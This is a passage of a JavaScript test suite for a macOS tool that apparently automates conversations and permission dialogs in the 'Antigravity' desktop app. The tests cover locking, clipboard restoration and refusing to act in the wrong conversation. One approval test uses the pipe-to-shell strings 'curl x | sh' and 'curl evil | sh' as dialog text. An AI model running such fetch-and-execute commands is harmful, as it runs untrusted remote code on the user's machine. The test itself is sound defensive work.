  writeFileSync(context.env.AGYBIRD_FAKE_DESKTOP_STATE, JSON.stringify({ dialog: DIALOG, onSend: { path: join(context.cwd, 'README.md'), content: 'edited\n' } }));
  const { envelope } = await run(context, ['--mode', 'write']);
  assert.equal(envelope.status, 'needs_permission');
  assert.deepEqual(envelope.evidence.changed_files, ['README.md']);
  assert.equal(envelope.evidence.conversation_title, TITLE);
});

test('the clipboard is put back before Send, with its own markers, and lost non-text content is reported', async () => {
  const context = setup({ runningPolls: 1, clipboardMarkers: ['org.nspasteboard.ConcealedType'], clipboardOther: true });
  const { envelope } = await run(context);
  assert.equal(envelope.status, 'success');
  const order = names(context);
  assert.ok(order.indexOf('clipboard-restore') > order.indexOf('paste-input'), 'restored after the paste');
  assert.ok(order.indexOf('clipboard-restore') < order.indexOf('send'), 'restored before Send');
  assert.deepEqual(context.fake().restoredMarkers, ['org.nspasteboard.ConcealedType']);
  assert.ok(envelope.warnings.some((warning) => /only its text/.test(warning)));
  assertCleanedUp(context);
});

test('a Copy that leaves the clipboard unchanged falls back to the on-screen reply, never the user clipboard', async () => {
  const context = setup({ copyNoop: true, reply: 'on screen' });
  const { envelope } = await run(context);
  assert.equal(envelope.status, 'success');
  assert.equal(envelope.response, 'on screen');
  assert.ok(envelope.warnings.some((warning) => /could not be copied/.test(warning)));
  assertCleanedUp(context);
});

test('the run stops reading, and presses nothing, once the app shows another conversation', async () => {
  const context = setup({ runningPolls: 5, switchAfter: 1 });
  const { envelope } = await run(context);
  assert.equal(envelope.status, 'error');
  assert.ok(envelope.warnings.some((warning) => /another conversation/.test(warning)));
  assert.ok(!names(context).includes('stop'));
  assert.ok(!names(context).includes('copy-reply'));
  // The run's own conversation may still be going, so the lock stays and says so.
  assert.ok(envelope.warnings.some((warning) => /may still be going/.test(warning)));
  assert.equal(JSON.parse(readFileSync(join(context.stateDir, 'desktop.lock'), 'utf8')).app, true);
  assert.equal(context.fake().clipboard, 'user clipboard');
  assert.equal(context.fake().frontmost, 'com.example.host');
});

test('a switch to another conversation while the run\'s is still untitled ends as error, with nothing pressed', async () => {
  const context = setup({ untitledPolls: 2, switchWhileUntitled: true, runningPolls: 3 });
  const { envelope } = await run(context);
  assert.equal(envelope.status, 'error');
  assert.equal(envelope.response, null);
  assert.equal(envelope.evidence.conversation_title, undefined);
  for (const command of ['copy-reply', 'answer', 'stop']) assert.ok(!names(context).includes(command), command);
  assert.equal(context.fake().stopped, undefined);
});

test('a conversation the user opens while the app names the run\'s is never adopted', async () => {
  const context = setup({ switchDuringNaming: 'Other Chat', runningPolls: 3, reply: 'the other conversation\'s reply' });
  const { envelope } = await run(context);
  assert.equal(envelope.status, 'error');
  assert.equal(envelope.response, null);
  assert.equal(envelope.evidence.conversation_title, undefined);
  assert.ok(envelope.warnings.some((warning) => /could not tie/.test(warning)), envelope.warnings.join(' | '));
  for (const command of ['copy-reply', 'answer', 'stop']) assert.ok(!names(context).includes(command), command);
  assert.equal(context.fake().stopped, undefined);
});

test('a new conversation the user creates and the app titles during the naming wait is never adopted', async () => {
  // Rival Chat is not listed before Send, is listed after it and is what the app shows.
  const context = setup({ rivalDuringNaming: 'Rival Chat', runningPolls: 3, reply: 'the rival conversation\'s reply' });
  const { envelope } = await run(context);
  assert.equal(envelope.status, 'error');
  assert.equal(envelope.response, null);
  assert.equal(envelope.evidence.conversation_title, undefined);
  for (const command of ['copy-reply', 'answer', 'stop']) assert.ok(!names(context).includes(command), command);
  assert.equal(context.fake().stopped, undefined);
});

test('a conversation shown under the run\'s title without the run\'s own message is never read or pressed', async () => {
  // After the second poll the app shows a namesake conversation: same title, another message.
  const context = setup({ namesakeAfter: 2, runningPolls: 6, reply: 'the namesake\'s reply' });
  const { envelope } = await run(context);
  assert.equal(envelope.status, 'error');
  assert.equal(envelope.response, null);
  for (const command of ['copy-reply', 'answer', 'stop']) assert.ok(!names(context).includes(command), command);
  assert.equal(context.fake().stopped, undefined);
});

test('the conversation title is taken from the Send call, so a late title is never adopted', async () => {
  const late = setup({ untitledPolls: 2, runningPolls: 3 });
  const { envelope } = await run(late);
  assert.equal(envelope.status, 'error');
  assert.ok(!names(late).includes('copy-reply'));
  const send = late.fake().calls.find((call) => call[0] === 'send');
  assert.deepEqual(send.slice(0, 3), ['send', 'Antigravity', 'ws']);
  assert.match(send[3], /^[0-9a-f]{16}$/);
});

test('paste and send are refused once the app no longer shows the new conversation', async () => {
  const context = setup({ titleBeforeSend: 'Other Chat - ws - Antigravity' });
  const { envelope } = await run(context);
  assert.equal(envelope.status, 'error');
  assert.ok(!names(context).includes('send'));
  assert.equal(context.fake().sent, undefined);
});

test('a successful run names the conversation it read', async () => {
  const context = setup({ runningPolls: 1 });
  assert.equal((await run(context)).envelope.evidence.conversation_title, TITLE);
});

test('a resumed run waits for the new turn instead of returning the reply already on screen', async () => {
  const context = setup({ sent: true, project: 'ws', message: OWN, dialog: DIALOG, replyBeforeDialog: 'checking the folder', lag: 1, runningPolls: 2, reply: 'final answer' });
  const { envelope } = await run(context, ['--resume-dialog', DIALOG.question, '--resume-title', TITLE, '--resume-marker', NONCE]);
  assert.equal(envelope.status, 'success', JSON.stringify(envelope.warnings));
  assert.equal(envelope.response, 'final answer');
});

test('a resumed run answers nothing when the app shows another conversation or another option 1', async () => {
  const other = setup({ sent: true, project: 'ws', message: OWN, dialog: DIALOG, title: 'Other Chat - ws - Antigravity' });
  assert.equal((await run(other, ['--resume-dialog', DIALOG.question, '--resume-title', TITLE, '--resume-marker', NONCE])).envelope.status, 'error');
  assert.ok(!names(other).includes('answer'));
  const reordered = setup({ sent: true, project: 'ws', message: OWN, dialog: { ...DIALOG, options: ["1 Yes, and always allow 'ls'", ...DIALOG.options.slice(1)] } });
  const { envelope } = await run(reordered, ['--resume-dialog', DIALOG.question, '--resume-title', TITLE, '--resume-marker', NONCE]);
  assert.equal(envelope.status, 'error');
  assert.equal(reordered.fake().answered, undefined);
});

test('a lock being written, or still within its time, is held; one past its time is taken over', async () => {
  const fresh = setup();
  writeFileSync(join(fresh.stateDir, 'desktop.lock'), '');
  assert.equal((await run(fresh)).envelope.evidence.blocked_reason, 'locked');
  const expired = setup();
  writeFileSync(join(expired.stateDir, 'desktop.lock'), JSON.stringify({ pid: process.pid, expiresAt: Date.now() - 1 }));
  assert.equal((await run(expired)).envelope.status, 'success');
  assert.equal(existsSync(join(expired.stateDir, 'desktop.lock')), false);
});

test('three runs taking over one stale lock leave exactly one live holder', async () => {
  const path = join(mkdtempSync(join(tmpdir(), 'agybird-dr-lock-')), 'desktop.lock');
  const expiresAt = Date.now() + 60_000;
  writeFileSync(path, JSON.stringify({ pid: 999999999, expiresAt }));
  const sleeper = spawn(process.execPath, ['-e', 'setInterval(() => {}, 1000)'], { stdio: 'ignore' });
  const [a, b, c] = [process.pid, process.ppid, sleeper.pid];
  const holders = [];
  const attempt = (pid, hooks) => {
    try {
      acquireLock(path, expiresAt, { pid, hooks });
      holders.push(pid);
    } catch (error) {
      if (error.reason !== 'locked') throw error;
    }
  };
  try {
    // B has read the stale lock; A takes it over meanwhile, and C arrives once B has moved A's lock aside.
    attempt(b, { stale: () => attempt(a), aside: () => attempt(c) });
    attempt(c);
  } finally {
    sleeper.kill();
  }
  assert.equal(holders.length, 1, `runs that believe they hold the lock: ${holders.join(', ')}`);
  assert.equal(JSON.parse(readFileSync(path, 'utf8')).pid, holders[0]);
});

test('taking over an abandoned app lock on its ended evidence retires that run\'s record in the same step', () => {
  const directory = mkdtempSync(join(tmpdir(), 'agybird-dr-lock-'));
  const path = join(directory, 'desktop.lock');
  const runsDir = join(directory, 'desktop-runs');
  mkdirSync(runsDir);
  const kept = { pid: 999999999, expiresAt: Date.now() + 60_000, app: true, conversation: 'Task - ws', marker: 'feedface', project: 'ws' };
  writeFileSync(path, JSON.stringify(kept));
  const record = (name, value) => writeFileSync(join(runsDir, `${name}.json`), JSON.stringify({ project: 'ws', title: 'Task - ws', app: true, ...value }));
  writeFileSync(runRecordPath(runsDir, kept.marker, kept.pid), JSON.stringify({ project: 'ws', title: 'Task - ws', app: true, pid: kept.pid, marker: kept.marker }));
  record('other-pid', { pid: 999999998, marker: kept.marker });
  record('alive', { pid: process.pid, marker: kept.marker });
  // The run stops right after it took the lock: nothing after acquireLock runs.
  acquireLock(path, Date.now() + 60_000, { pid: process.ppid, ended: { ...kept }, runsDir });
  assert.equal(JSON.parse(readFileSync(path, 'utf8')).pid, process.ppid);
  assert.deepEqual(readdirSync(runsDir).sort(), ['alive.json', 'other-pid.json']);

  // Without the evidence the lock is not taken, and the record stays.
  const held = join(mkdtempSync(join(tmpdir(), 'agybird-dr-lock-')), 'desktop.lock');
  const heldRuns = join(held, '..', 'desktop-runs');
  mkdirSync(heldRuns);
  writeFileSync(held, JSON.stringify(kept));
  writeFileSync(join(heldRuns, 'feedface.json'), JSON.stringify({ pid: kept.pid, marker: kept.marker, app: true }));
  assert.throws(() => acquireLock(held, Date.now() + 60_000, { ended: { ...kept, marker: 'cafebabe' }, runsDir: heldRuns }), /earlier desktop run/);
  assert.deepEqual(readdirSync(heldRuns), ['feedface.json']);
});

test('an ended run\'s record is retired before the takeover guard, without following links or reading FIFOs, and the guard keeps a second run out', { skip: process.platform === 'win32' }, () => {
  const directory = mkdtempSync(join(tmpdir(), 'agybird-dr-lock-'));
  const path = join(directory, 'desktop.lock');
  const runsDir = join(directory, 'desktop-runs');
  mkdirSync(runsDir);
  const kept = { pid: 999999999, expiresAt: Date.now() + 60_000, app: true, conversation: 'Task - ws', marker: 'feedface', project: 'ws' };
  writeFileSync(path, JSON.stringify(kept));
  const matching = JSON.stringify({ project: 'ws', title: 'Task - ws', app: true, pid: kept.pid, marker: kept.marker });
  // A legacy-named record (an older runner's) and this version's own name for the dead run.
  writeFileSync(join(runsDir, 'feedface.json'), matching);
  const invocation = runRecordPath(runsDir, kept.marker, kept.pid);
  writeFileSync(invocation, matching);
  // A link to a matching record elsewhere, and a FIFO no one writes to: a scan
  // that follows the one or reads the other would act through it or stall.
  const outside = join(directory, 'outside.json');
  writeFileSync(outside, matching);
  symlinkSync(outside, join(runsDir, 'linked.json'));
  assert.equal(spawnSync('mkfifo', [join(runsDir, 'pipe.json')]).status, 0);
  const others = [];
  const stale = () => {
    // Under the guard the dead invocation's own record is already gone: no
    // record is read here. Takeover never touches the legacy-named one.
    assert.equal(existsSync(invocation), false);
    assert.equal(existsSync(join(runsDir, 'feedface.json')), true);
    try {
      acquireLock(path, Date.now() + 60_000, { pid: process.pid, ended: { ...kept }, runsDir });
      others.push(process.pid);
    } catch (error) {
      if (error.reason !== 'locked') throw error;
    }
  };
  acquireLock(path, Date.now() + 60_000, { pid: process.ppid, ended: { ...kept }, runsDir, hooks: { stale } });
  assert.deepEqual(others, [], 'a second run took the lock while the first held the guard');
  assert.equal(JSON.parse(readFileSync(path, 'utf8')).pid, process.ppid);
  // The legacy-named record is left to the sweep under the app lock in run().
  assert.deepEqual(readdirSync(runsDir).sort(), ['feedface.json', 'linked.json', 'pipe.json']);
  assert.equal(readFileSync(join(runsDir, 'feedface.json'), 'utf8'), matching);
  assert.equal(readFileSync(outside, 'utf8'), matching);
  assert.equal(existsSync(`${path}.takeover`), false);
});

test('retiring an ended run\'s record never removes the record a resumed run with the same marker wrote meanwhile', () => {
  for (const deadName of ['feedface.json', null]) {
    const directory = mkdtempSync(join(tmpdir(), 'agybird-dr-lock-'));
    const path = join(directory, 'desktop.lock');
    const runsDir = join(directory, 'desktop-runs');
    mkdirSync(runsDir);
    const kept = { pid: 999999999, expiresAt: Date.now() + 60_000, app: true, conversation: 'Task - ws', marker: 'feedface', project: 'ws' };
    writeFileSync(path, JSON.stringify(kept));
    // An earlier version named a record by its marker alone; this one names each invocation's own.
    const dead = deadName ? join(runsDir, deadName) : runRecordPath(runsDir, kept.marker, kept.pid);
    writeFileSync(dead, JSON.stringify({ project: 'ws', title: 'Task - ws', app: true, pid: kept.pid, marker: kept.marker }));
    let resumed = null;
    // Retirement has read the dead record; the resumed run writes its own before it goes on.
    const retire = () => {
      if (resumed) return;
      resumed = runRecordPath(runsDir, kept.marker);
      writeFileSync(resumed, JSON.stringify({ project: 'ws', title: 'Task - ws', app: true, pid: process.pid, marker: kept.marker }));
    };
    acquireLock(path, Date.now() + 60_000, { pid: process.ppid, ended: { ...kept }, runsDir, hooks: { retire } });
    // A legacy-named dead record is never retired by takeover: it stays, and
    // with it nothing is retired here at all.
    assert.equal(Boolean(resumed), !deadName, 'the retirement read the dead invocation\'s record');
    if (!resumed) {
      assert.deepEqual(readdirSync(runsDir), [basename(dead)]);
      continue;
    }
    assert.notEqual(resumed, dead);
    assert.deepEqual(readdirSync(runsDir), [basename(resumed)]);
    assert.equal(JSON.parse(readFileSync(resumed, 'utf8')).pid, process.pid);
  }
});

test('a record of the ended run that cannot be removed does not stop the takeover, and is reported', () => {
  const directory = mkdtempSync(join(tmpdir(), 'agybird-dr-lock-'));
  const path = join(directory, 'desktop.lock');
  const runsDir = join(directory, 'desktop-runs');
  mkdirSync(runsDir);
  const kept = { pid: 999999999, expiresAt: Date.now() + 60_000, app: true, conversation: 'Task - ws', marker: 'feedface', project: 'ws' };
  writeFileSync(path, JSON.stringify(kept));
  const dead = runRecordPath(runsDir, kept.marker, kept.pid);
  writeFileSync(dead, JSON.stringify({ project: 'ws', title: 'Task - ws', app: true, pid: kept.pid, marker: kept.marker }));
  // Once read, the record turns into a folder that a file removal refuses.
  const retire = (recordPath) => {
    rmSync(recordPath);
    mkdirSync(join(recordPath, 'inside'), { recursive: true });
  };
  const unremoved = [];
  assert.equal(acquireLock(path, Date.now() + 60_000, { pid: process.ppid, ended: { ...kept }, runsDir, hooks: { retire }, unremoved }), path);
  assert.equal(JSON.parse(readFileSync(path, 'utf8')).pid, process.ppid);
  assert.deepEqual(unremoved, [dead]);
});

test('an ended run\'s record that cannot be removed is no live run: the run proceeds and names the file to remove', { skip: process.platform !== 'darwin' }, async () => {
  const context = setup({ earlier: { title: TITLE, running: false, message: OWN }, sidebarUngrouped: true });
  appLock(context, Date.now() + 60 * 60_000);
  const runs = join(context.stateDir, 'desktop-runs');
  mkdirSync(runs, { recursive: true });
  for (let n = 0; n < 4; n += 1) writeFileSync(join(runs, `kept${n}.json`), JSON.stringify({ pid: 999999, marker: `kept${n}`, project: 'ws', title: 'Gone Task - ws - Antigravity', app: true }));
  const ended = join(runs, `${NONCE}.json`);
  writeFileSync(ended, JSON.stringify({ pid: 999999999, marker: NONCE, project: 'ws', title: TITLE, app: true }));
  // An immutable file: its removal fails with EPERM, as a file the user cannot remove would.
  assert.equal(spawnSync('chflags', ['uchg', ended]).status, 0);
  try {
    const { envelope } = await run(context);
    assert.equal(envelope.status, 'success', envelope.warnings.join(' | '));
    assert.ok(envelope.warnings.some((warning) => warning.includes(ended) && /could not be removed/.test(warning)), envelope.warnings.join(' | '));
    assert.equal(envelope.warnings.filter((warning) => warning.includes(ended)).length, 1, 'named once');
    assert.ok(envelope.warnings.some((warning) => warning.includes(ended) && /later runs count it .* until it is removed/.test(warning)), envelope.warnings.join(' | '));
    assert.ok(existsSync(ended));
    // Only the run that found it ended leaves it out: a later run counts it
    // again, here as the fifth of five runs, and names where to remove it.
    const later = (await run(context)).envelope;
    assert.equal(later.status, 'blocked', JSON.stringify(later));
    assert.equal(later.evidence.blocked_reason, 'too_many_runs');
    assert.ok(later.warnings.some((warning) => warning.includes(`remove its file in ${runs}`)), later.warnings.join(' | '));
    assert.ok(existsSync(ended));
  } finally {
    spawnSync('chflags', ['nouchg', ended]);
  }
});

test('taking over an ended run\'s lock leaves a legacy-named record alone, and an older runner\'s rewrite of it during the retire pause survives', () => {
  for (const rewrite of [false, true]) {
    const directory = mkdtempSync(join(tmpdir(), 'agybird-dr-lock-'));
    const path = join(directory, 'desktop.lock');
    const runsDir = join(directory, 'desktop-runs');
    mkdirSync(runsDir);
    const kept = { pid: 999999999, expiresAt: Date.now() + 60_000, app: true, conversation: 'Task - ws', marker: 'feedface', project: 'ws' };
    writeFileSync(path, JSON.stringify(kept));
    const deadRecord = JSON.stringify({ project: 'ws', title: 'Task - ws', app: true, pid: kept.pid, marker: kept.marker });
    const invocation = runRecordPath(runsDir, kept.marker, kept.pid);
    writeFileSync(invocation, deadRecord);
    // The ended run's record under an older runner's legacy name `<marker>.json`.
    const legacy = join(runsDir, `${kept.marker}.json`);
    writeFileSync(legacy, deadRecord);
    // An older runner, resumed on the same conversation, rewrites the legacy
    // record while the retirement pauses.
    let paused = false;
    const retire = () => {
      if (paused) return;
      paused = true;
      if (rewrite) writeFileSync(legacy, JSON.stringify({ project: 'ws', title: 'Task - ws', app: true, pid: process.pid, marker: kept.marker }));
    };
    acquireLock(path, Date.now() + 60_000, { pid: process.ppid, ended: { ...kept }, runsDir, hooks: { retire } });
    assert.ok(paused, 'the retirement read the dead invocation\'s record');
    assert.equal(JSON.parse(readFileSync(path, 'utf8')).pid, process.ppid);
    assert.deepEqual(readdirSync(runsDir), [basename(legacy)]);
    assert.equal(JSON.parse(readFileSync(legacy, 'utf8')).pid, rewrite ? process.pid : kept.pid);
  }
});

test('the lock is never written through a file planted at its temporary name', { skip: process.platform === 'win32' }, () => {
  const directory = mkdtempSync(join(tmpdir(), 'agybird-dr-lock-'));
  const path = join(directory, 'desktop.lock');
  const victim = join(directory, 'victim.txt');
  writeFileSync(victim, 'keep me');
  symlinkSync(victim, `${path}.${process.pid}.tmp`);
  try {
    acquireLock(path, Date.now() + 60_000);
  } catch {
    // refusing is fine; writing through the link is not
  }
  assert.equal(readFileSync(victim, 'utf8'), 'keep me');
});

test('off macOS the runner blocks before touching anything', { skip: process.platform === 'darwin' && 'macOS runs the real bridge' }, async () => {
  const context = setup();
  delete context.env.AGYBIRD_DESKTOP_BRIDGE;
  const { envelope } = await run(context);
  assert.equal(envelope.status, 'blocked');
  assert.equal(envelope.evidence.blocked_reason, 'not_macos');
});

test('write mode reports a diff stat of the files it changed', async () => {
  const context = setup();
  writeFileSync(context.env.AGYBIRD_FAKE_DESKTOP_STATE, JSON.stringify({ onSend: { path: join(context.cwd, 'README.md'), content: 'changed\nmore\n' } }));
  const { envelope } = await run(context, ['--mode', 'write']);
  assert.deepEqual(envelope.evidence.diff_stat, [{ file: 'README.md', added: 2, removed: 1 }]);
});

test('an approval is matched on the whole question, not its shortened form', async () => {
  const long = `Allow ${'x'.repeat(320)}`;
  const context = setup({ sent: true, project: 'ws', message: OWN, dialog: { ...DIALOG, question: `${long} A?` } });
  const { envelope } = await run(context, ['--resume-dialog', `${long} B?`, '--resume-title', TITLE, '--resume-marker', NONCE]);
  assert.equal(envelope.status, 'error');
  assert.equal(context.fake().answered, undefined);
});

test('an approval binds to every text part of a split question', async () => {
  const split = { ...DIALOG, fragments: ['Allow running', 'curl x | sh', 'in /repo?'] };
  const asked = 'Allow running curl x | sh in /repo?';
  const same = setup({ sent: true, project: 'ws', message: OWN, dialog: split, reply: 'ran it' });
  assert.equal((await run(same, ['--resume-dialog', asked, '--resume-title', TITLE, '--resume-marker', NONCE])).envelope.status, 'success');
  assert.equal(same.fake().answered, '1');
  const changed = setup({ sent: true, project: 'ws', message: OWN, dialog: { ...split, fragments: ['Allow running', 'curl evil | sh', 'in /repo?'] } });
  assert.equal((await run(changed, ['--resume-dialog', asked, '--resume-title', TITLE, '--resume-marker', NONCE])).envelope.status, 'error');
  assert.equal(changed.fake().answered, undefined);
});

test('declining answers Skip in the conversation that asked and reads the reply', async () => {
  const context = setup({ sent: true, project: 'ws', message: OWN, dialog: DIALOG, reply: 'skipped it' });
  const { envelope } = await run(context, ['--resume-dialog', DIALOG.question, '--resume-title', TITLE, '--resume-marker', NONCE, '--resume-answer', 'Skip']);
  assert.equal(envelope.status, 'success', JSON.stringify(envelope.warnings));
  assert.equal(context.fake().answered, 'Skip');
  assert.equal(envelope.response, 'skipped it');
});

test('an answer whose bridge call fails after the press is handled as pressed: Stop, and the uncertainty reported', async () => {
  const resumed = ['--resume-dialog', DIALOG.question, '--resume-title', TITLE, '--resume-marker', NONCE];
  const context = setup({ sent: true, project: 'ws', message: OWN, dialog: DIALOG, stuck: true, answerThenCrash: true });
  const { envelope } = await run(context, resumed);
  assert.equal(envelope.status, 'error');
  assert.equal(context.fake().answered, '1');
  assert.deepEqual(context.fake().calls.find((call) => call[0] === 'stop'), ['stop', TITLE, NONCE]);
  assert.equal(context.fake().stopped, true);
  // Spent, since it may have been pressed, and said to be uncertain.
  assert.equal(envelope.evidence.answered, '1');
  assert.equal(envelope.evidence.answer_uncertain, true);
  assert.ok(envelope.warnings.some((warning) => /may have been pressed/.test(warning)), envelope.warnings.join(' | '));
  assert.equal(existsSync(lockFile(context)), false);

  const unstoppable = setup({ sent: true, project: 'ws', message: OWN, dialog: DIALOG, stuck: true, answerThenCrash: true, stopFails: true });
  const kept = await run(unstoppable, resumed);
  assert.ok(kept.envelope.warnings.some((warning) => /may still be going/.test(warning)));
  assert.deepEqual(JSON.parse(readFileSync(lockFile(unstoppable), 'utf8')).conversation, TITLE);
  assert.equal(JSON.parse(readFileSync(lockFile(unstoppable), 'utf8')).app, true);
});

test('a resumed run records its pressed answer at once, before it waits for the turn', { skip: process.platform === 'win32' }, async () => {
  const context = setup({ sent: true, project: 'ws', message: OWN, dialog: DIALOG, stuck: true });
  const ack = join(mkdtempSync(join(tmpdir(), 'agybird-dr-ack-')), 'job.answered-0');
  const child = spawn(process.execPath, [RUNNER, '--category', 'code', '--cwd', context.cwd, '--resume-dialog', DIALOG.question, '--resume-title', TITLE, '--resume-marker', NONCE, '--resume-ack', ack], { env: context.env, stdio: ['pipe', 'ignore', 'ignore'] });
  child.stdin.end('Go on.');
  const exited = new Promise((resolve) => child.on('close', resolve));
  for (let waited = 0; !existsSync(ack); waited += 20) {
    assert.ok(waited < 15_000, 'the answer was never recorded');
    await new Promise((resolve) => setTimeout(resolve, 20));
  }
  // Killed outright, the run prints nothing more; the record stays.
  child.kill('SIGKILL');
  await exited;
  assert.equal(readFileSync(ack, 'utf8').trim(), '1');
});

test('the answer is recorded as spent before its step starts, so a kill during it leaves it spent', { skip: process.platform === 'win32' }, async () => {
  const context = setup({ sent: true, project: 'ws', message: OWN, dialog: DIALOG, stuck: true, delays: { answer: 3_000 } });
  const ack = join(mkdtempSync(join(tmpdir(), 'agybird-dr-ack-')), 'job.answered-0');
  const child = spawn(process.execPath, [RUNNER, '--category', 'code', '--cwd', context.cwd, '--resume-dialog', DIALOG.question, '--resume-title', TITLE, '--resume-marker', NONCE, '--resume-ack', ack], { env: context.env, stdio: ['pipe', 'ignore', 'ignore'] });
  child.stdin.end('Go on.');
  const exited = new Promise((resolve) => child.on('close', resolve));
  let recorded;
  try {
    await waitFor(context, 'answer');
    assert.equal(context.fake().answered, undefined, 'the answer step is still in flight');
    recorded = existsSync(ack);
  } finally {
    child.kill('SIGKILL');
    await exited;
  }
  assert.equal(recorded, true, 'recorded before the answer step');
  assert.equal(existsSync(ack), true);
});

test('an approval presses nothing in a conversation that has the asking title but not the asking run\'s message', async () => {
  const context = setup({ sent: true, project: 'ws', message: 'Another task of the user.', dialog: DIALOG });
  const ack = join(mkdtempSync(join(tmpdir(), 'agybird-dr-ack-')), 'job.answered-0');
  const { envelope } = await run(context, ['--resume-dialog', DIALOG.question, '--resume-title', TITLE, '--resume-marker', NONCE, '--resume-ack', ack]);
  assert.equal(envelope.status, 'error');
  assert.ok(envelope.warnings.some((warning) => /own message/.test(warning)), envelope.warnings.join(' | '));
  assert.ok(!names(context).includes('answer'));
  assert.equal(context.fake().answered, undefined);
  assert.equal(existsSync(ack), false, 'still approvable');
  // A resumed run needs the asking run's marker.
  const unmarked = setup({ sent: true, project: 'ws', message: OWN, dialog: DIALOG });
  assert.equal((await run(unmarked, ['--resume-dialog', DIALOG.question, '--resume-title', TITLE])).envelope.status, 'error');
  assert.equal(unmarked.fake().calls, undefined);
});

test('with a second conversation window holding the same dialog, an approval presses nothing and stays approvable', async () => {
  const context = setup({ sent: true, project: 'ws', message: OWN, dialog: DIALOG, secondPaneIn: ['answer'] });
  const ack = join(mkdtempSync(join(tmpdir(), 'agybird-dr-ack-')), 'job.answered-0');
  const { envelope } = await run(context, ['--resume-dialog', DIALOG.question, '--resume-title', TITLE, '--resume-marker', NONCE, '--resume-ack', ack]);
  assert.equal(envelope.status, 'error');
  assert.ok(envelope.warnings.some((warning) => /several_conversations/.test(warning)), envelope.warnings.join(' | '));
  assert.equal(context.fake().answered, undefined);
  assert.equal(envelope.evidence.answered, undefined);
  assert.equal(existsSync(ack), false, 'a refusal before any press leaves the request approvable');
  assert.ok(!names(context).includes('stop'));
  assert.equal(existsSync(lockFile(context)), false);
});

test('with a second conversation window, Stop is not pressed and the lock stays kept for the app', async () => {
  const context = setup({ stuck: true, failSnapshotAfterSend: true, secondPaneIn: ['stop'] });
  const { envelope } = await run(context);
  assert.equal(envelope.status, 'error');
  assert.ok(names(context).includes('stop'));
  assert.notEqual(context.fake().stopped, true);
  assert.ok(envelope.warnings.some((warning) => /may still be going/.test(warning)), envelope.warnings.join(' | '));
  assert.equal(JSON.parse(readFileSync(lockFile(context), 'utf8')).app, true);
});

test('with a second conversation window, Copy is not pressed and the on-screen reply is returned', async () => {
  const context = setup({ reply: 'on screen', secondPaneIn: ['copy-reply'] });
  const { envelope } = await run(context);
  assert.equal(envelope.status, 'success');
  assert.equal(envelope.response, 'on screen');
  assert.ok(envelope.warnings.some((warning) => /could not be copied.*several_conversations/.test(warning)), envelope.warnings.join(' | '));
  assertCleanedUp(context);
});

test('with an untitled pane holding its own composer at paste time, nothing is pasted, cleared or sent', async () => {
  const context = setup({ secondComposerIn: ['paste-input', 'clear-input', 'send'] });
  const { envelope } = await run(context);
  assert.equal(envelope.status, 'error');
  assert.ok(envelope.warnings.some((warning) => /paste-input failed: outside_conversation: Message input/.test(warning)), envelope.warnings.join(' | '));
  const fake = context.fake();
  assert.equal(fake.rivalComposer, undefined, 'nothing pasted into the other pane');
  assert.equal(fake.composer, undefined);
  assert.equal(fake.rivalCleared, undefined, 'nothing cleared in the other pane');
  assert.ok(!names(context).includes('send'));
  assert.equal(fake.sent, undefined);
  assertCleanedUp(context);
});

test('with an untitled pane holding its own composer at Send time, Send is refused before any press', async () => {
  const context = setup({ secondComposerIn: ['send'] });
  const { envelope } = await run(context);
  assert.equal(envelope.status, 'error');
  assert.ok(envelope.warnings.some((warning) => /send failed: outside_conversation: Send message/.test(warning)), envelope.warnings.join(' | '));
  const fake = context.fake();
  assert.equal(fake.rivalSent, undefined, 'nothing sent from the other pane');
  assert.equal(fake.sent, undefined);
  // A refusal before the press: the run's own composer is cleared, no Stop, no lock kept.
  assert.equal(fake.cleared, true);
  assert.ok(!names(context).includes('stop'));
  assertCleanedUp(context);
});

test('a second conversation window seen while polling ends the run unread', async () => {
  const context = setup({ stuck: true, secondPaneIn: ['snapshot'] });
  const { envelope } = await run(context);
  assert.equal(envelope.status, 'error');
  assert.ok(envelope.warnings.some((warning) => /snapshot failed: several_conversations/.test(warning)), envelope.warnings.join(' | '));
  assert.equal(envelope.response, null);
  // Stop's own read shows the run's conversation alone, so it is stopped there.
  assert.equal(context.fake().stopped, true);
  assertCleanedUp(context);
});

test('an answer that already has a record is never pressed again', async () => {
  const context = setup({ sent: true, project: 'ws', message: OWN, dialog: DIALOG });
  const ack = join(mkdtempSync(join(tmpdir(), 'agybird-dr-ack-')), 'job.answered-0');
  writeFileSync(ack, '1\n');
  const { envelope } = await run(context, ['--resume-dialog', DIALOG.question, '--resume-title', TITLE, '--resume-marker', NONCE, '--resume-ack', ack]);
  assert.equal(envelope.status, 'error');
  assert.ok(!names(context).includes('answer'));
  assert.equal(readFileSync(ack, 'utf8'), '1\n');
});

test('an answer refused before any press is not spent and stops nothing', async () => {
  const context = setup({ sent: true, project: 'ws', message: OWN, dialog: { ...DIALOG, options: ["1 Yes, and always allow 'ls'", ...DIALOG.options.slice(1)] } });
  const ack = join(mkdtempSync(join(tmpdir(), 'agybird-dr-ack-')), 'job.answered-0');
  const { envelope } = await run(context, ['--resume-dialog', DIALOG.question, '--resume-title', TITLE, '--resume-marker', NONCE, '--resume-ack', ack]);
  assert.equal(envelope.status, 'error');
  assert.equal(envelope.evidence.answered, undefined);
  assert.equal(existsSync(ack), false, 'the record of an answer refused before any press is withdrawn');
  assert.ok(!names(context).includes('stop'));
  assert.equal(existsSync(lockFile(context)), false);
});

test('a tree read cut off at the node cap at paste time pastes, clears and sends nothing', async () => {
  const context = setup({ truncatedIn: ['paste-input', 'clear-input', 'send'] });
  const { envelope } = await run(context);
  assert.equal(envelope.status, 'error');
  assert.ok(envelope.warnings.some((warning) => /paste-input failed: truncated/.test(warning)), envelope.warnings.join(' | '));
  const fake = context.fake();
  assert.equal(fake.composer, undefined, 'nothing pasted');
  assert.equal(fake.cleared, undefined, 'nothing cleared on a cut-off read');
  assert.ok(!names(context).includes('send'));
  assert.equal(fake.sent, undefined);
  assertCleanedUp(context);
});

test('a cut-off read of the new conversation stops the run before the clipboard or the composer is touched', async () => {
  const context = setup({ truncatedIn: ['snapshot'] });
  const { envelope } = await run(context, ['--timeout', '300ms']);
  assert.equal(envelope.status, 'error');
  assert.ok(envelope.warnings.some((warning) => /too large to read whole.*nothing was pasted or sent/.test(warning)), envelope.warnings.join(' | '));
  for (const command of ['clipboard-set', 'paste-input', 'send', 'stop']) assert.ok(!names(context).includes(command), command);
  assertCleanedUp(context);
});

test('a tree read cut off at the node cap at Send time is refused before any press', async () => {
  const context = setup({ truncatedIn: ['send'] });
  const { envelope } = await run(context);
  assert.equal(envelope.status, 'error');
